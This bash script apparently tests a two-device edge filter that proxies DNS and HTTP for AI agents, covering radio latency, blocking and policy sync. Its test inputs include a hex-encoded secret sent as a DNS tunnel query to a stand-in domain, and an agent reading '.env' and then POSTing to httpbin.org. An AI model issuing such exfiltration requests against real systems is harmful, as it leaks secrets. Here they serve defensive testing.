#!/usr/bin/env bash
# Dual-PoP edge sync over ESP-NOW (receipt 026).
# Requires 2 M5StickC Plus PoPs running pop.inc and pop/tools/bridge.py.
#   PoP 0: DNS 127.0.0.1:5301, HTTP proxy 127.0.0.1:8891
#   PoP 1: DNS 127.0.0.1:5302, HTTP proxy 127.0.0.1:8892
set -euo pipefail
curl -s "http://127.0.0.1:8898/reset" >/dev/null
curl -s "http://127.0.0.1:8898/adapter?pop=0&dns=7&http=7" >/dev/null
sleep 0.1

dns_q() {
  local pop="$1"; local port=$((5301 + pop)) cl="$2" type="$3" name="$4"
  local ans
  ans=$(dig @127.0.0.1 -p "$port" +tries=1 +time=3 +subnet="10.0.0.$cl/32" "$name" "$type" +short | head -1)
  local last
  last=$(tail -1 /tmp/pocket.jsonl)
  python3 -c 'import json,sys; d=json.loads(sys.argv[1]); print(f"pop={d[\"pop\"]}({d[\"popId\"]}) dns client={d[\"client\"]} {sys.argv[2]} {d[\"name\"]} -> {\"BLOCK \"+\",\".join(d[\"why\"]) if d[\"block\"] else \"allow\"} stick={d[\"stickUs\"]}us answer={sys.argv[3] or \"<none>\"}")' "$last" "$type" "$ans"
}

http_q() {
  local pop="$1"; local port=$((8891 + pop)) ag="$2" method="$3" url="$4"
  local code
  code=$(curl -s -o /dev/null -w '%{http_code}/%{http_connect}' --max-time 8 -x "http://agent${ag}:x@127.0.0.1:${port}" -X "$method" "$url" || true)
  local last
  last=$(tail -1 /tmp/pocket.jsonl)
  python3 -c 'import json,sys; d=json.loads(sys.argv[1]); print(f"pop={d[\"pop\"]}({d[\"popId\"]}) http agent={d[\"agent\"]} {sys.argv[2]} {sys.argv[3]} -> status={sys.argv[4]} {\"BLOCK \"+\",\".join(d[\"why\"]) if d[\"block\"] else \"allow\"} stick={d[\"stickUs\"]}us")' "$last" "$method" "$url" "$code"
}

echo "== ESP-NOW radio RTT (20 pings: PoP 0 -> PoP 1 -> PoP 0)"
python3 - <<'EOF'
import json, urllib.request
rtts, rssis, peer = [], [], None
for _ in range(20):
    d = json.loads(urllib.request.urlopen("http://127.0.0.1:8898/ping?pop=0", timeout=3).read())
    if d.get("ok"):
        rtts.append(d["rttUs"]); rssis.append(d["rssi"]); peer = d["peerId"]
rtts.sort()
print(json.dumps({"ok": len(rtts), "of": 20, "peerId": peer, "minUs": rtts[0] if rtts else -1, "p50Us": rtts[len(rtts)//2] if rtts else -1, "maxUs": rtts[-1] if rtts else -1, "rssiDbm": rssis[len(rssis)//2] if rssis else 0}))
EOF

echo
echo "== CROSS-POP DNS: internal lookup on PoP 0 -> tunnel exfil on PoP 1"
dns_q 0 2 A vault.corp.internal
dns_q 1 2 TXT 7265647465616d2d7365637265742d746f6b656e.x7.example.com

echo
echo "== CROSS-POP AGENT: secret read on PoP 0 -> POST egress on PoP 1"
http_q 0 2 GET http://httpbin.org/anything/.env
http_q 1 2 POST http://httpbin.org/post
http_q 1 5 POST http://httpbin.org/post

echo
echo "== 1-BYTE GLOBAL POLICY PUSH: flip PoP 0 only -> PoP 1 updates over ESP-NOW"
curl -s "http://127.0.0.1:8898/adapter?pop=0&dns=7&http=3" >/dev/null
sleep 0.05
echo "pop1 adapter after PoP 0 flip: $(curl -s 'http://127.0.0.1:8898/stats?pop=1' | python3 -c 'import json,sys; d=json.load(sys.stdin); print(d[\"dnsAdapter\"], d[\"httpAdapter\"])')"
http_q 1 2 POST http://httpbin.org/post
curl -s "http://127.0.0.1:8898/adapter?pop=0&dns=7&http=7" >/dev/null
sleep 0.05
echo "pop1 adapter after PoP 0 restore: $(curl -s 'http://127.0.0.1:8898/stats?pop=1' | python3 -c 'import json,sys; d=json.load(sys.stdin); print(d[\"dnsAdapter\"], d[\"httpAdapter\"])')"
http_q 1 2 POST http://httpbin.org/post

echo
echo "== FINAL POP STATS"
curl -s "http://127.0.0.1:8898/pops"
echo
